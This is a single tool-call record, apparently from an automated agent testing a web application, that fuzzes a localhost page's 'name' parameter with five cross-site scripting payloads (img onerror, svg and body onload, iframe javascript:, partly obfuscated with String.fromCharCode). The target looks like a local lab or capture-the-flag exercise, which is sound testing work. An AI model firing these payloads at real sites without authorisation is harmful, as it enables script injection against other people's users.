# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"Sorry","max-requests":5,"method":"GET","query":{"name":"{{params(p)}}"},"url":"http://127.0.0.1:32849/page","variables":{"p":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e","\u003csvg onload=alert(String.fromCharCode(88,83,83))\u003e","\u003cbody onload=alert(String.fromCharCode(88,83,83))\u003e","\u003ciframe src=javascript:alert(String.fromCharCode(88,83,83))\u003e"]}},"identifier":"xss_payload_batch"}
```

